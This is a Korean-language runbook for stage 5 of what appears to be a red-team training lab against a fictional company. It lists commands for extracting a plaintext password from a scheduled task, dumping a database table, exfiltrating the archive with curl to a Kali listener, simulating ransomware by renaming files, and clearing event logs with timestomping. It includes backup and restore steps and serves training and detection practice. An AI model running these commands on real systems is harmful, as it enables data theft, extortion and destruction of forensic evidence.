# 5단계 — 데이터 유출 · 랜섬웨어 모사 · 안티포렌식

> 3단계 DA 세션(SKY-DC01) 필요. 유출 → 랜섬 → 안티포렌식 순서.

## 사전 준비 (Kali)

```bash
# 유출 수신 서버 기동
python3 stage5-exfil-skylock/01-exfil-receiver.py --port 8080
# → 0.0.0.0:8080 대기, received/ 폴더에 저장
```

---

## STEP 1 — 예약작업에서 자격증명 확보 (SKY-DC01 DA 세션)

```
# A5-01: svc_backup 예약작업에서 backup_admin 평문 credential 확보
schtasks /query /tn "SkyLogis_DB_Backup" /xml
```

**확인할 것:** `<Credentials><Password>...</Password>` 에서 `backup_admin` 비밀번호.

---

## STEP 2 — DB 덤프 (SKY-DC01 DA 세션)

```
# A5-02: backup_admin으로 DB 접속 → 민감 테이블 덤프
mysql -h 10.20.30.20 -u backup_admin -p skylogis_db ^
  -e "SELECT * FROM shipment_recipients;" > C:\Users\Public\recipients_dump.csv
```

비밀번호 입력: `<accounts-registry.md §3: backup_admin>`

```
# A5-03: 압축
powershell Compress-Archive -Path C:\Users\Public\recipients_dump.csv -DestinationPath C:\Users\Public\dump.zip
```

---

## STEP 3 — 외부 유출 (SKY-DC01 DA 세션)

```
# A5-04: curl HTTP POST로 Kali 수신 서버에 전송 (D-40)
curl -X POST -F "file=@C:\Users\Public\dump.zip" http://<KALI_IP>:8080/upload
```

**확인:** Kali 수신 서버 터미널에서 `[+] 수신:` 메시지 + SHA-256 해시.

---

## STEP 4 — 랜섬웨어 모사 (SKY-PC01 + SKY-FS01)

> SKY-PC01에서 실행. 두 경로 대상으로 확장자 변경.

```powershell
# A5-05: .SKYLOCK 확장자 변경 (암호화 없음, S-08)
.\03-skylock-ransom-sim.ps1
# 기본 대상:
#   C:\Users\Public\Documents\결산
#   \\SKY-FS01\Finance
```

**확인할 것:**
- 파일들이 `.xlsx.SKYLOCK`, `.docx.SKYLOCK`으로 변경
- `README_SKYLOCK.txt` 랜섬노트 생성
- 원복 로그: `%TEMP%\skylock_rename_log.csv`

---

## STEP 5 — 안티포렌식 모사 (SKY-PC01 / SKY-DC01)

> **반드시 공격 직전 EVTX를 별도 내보내 원본 보존 후 수행.**

```powershell
# A5-06, A5-07: 이벤트 로그 삭제 + 타임스톰핑
.\04-antiforensics-sim.ps1
```

**확인할 것:**
- EVTX 백업: `C:\Users\Public\evtx-backup\` 에 3개 파일
- Security 로그 삭제 → Event ID 1102 발생
- System 로그 삭제 → Event ID 104 발생
- `README_SKYLOCK.txt`의 CreationTime이 2026-01-15로 변조
- Wazuh archives에 삭제 전 사본 보존 확인

---

## STEP 6 — 원복 (실습 종료 후)

```powershell
# 확장자 원복
.\05-restore-extensions.ps1

# 또는 VM 스냅샷으로 복원
```

---

## 완료 체크리스트

- [ ] 예약작업에서 `backup_admin` 평문 비밀번호 확보
- [ ] `shipment_recipients` 덤프 + 압축
- [ ] Kali로 유출 전송 완료 (SHA-256 기록)
- [ ] `.SKYLOCK` 확장자 변경 (SKY-PC01 + SKY-FS01)
- [ ] 랜섬노트 생성 확인
- [ ] EVTX 백업 후 이벤트 로그 삭제
- [ ] 타임스톰핑 (SI ↔ FN 불일치)
- [ ] 시각 기록 (각 행위 ID별 UTC 타임스탬프)
- [ ] 수신 파일·크랙 결과·덤프는 실습 종료 후 삭제
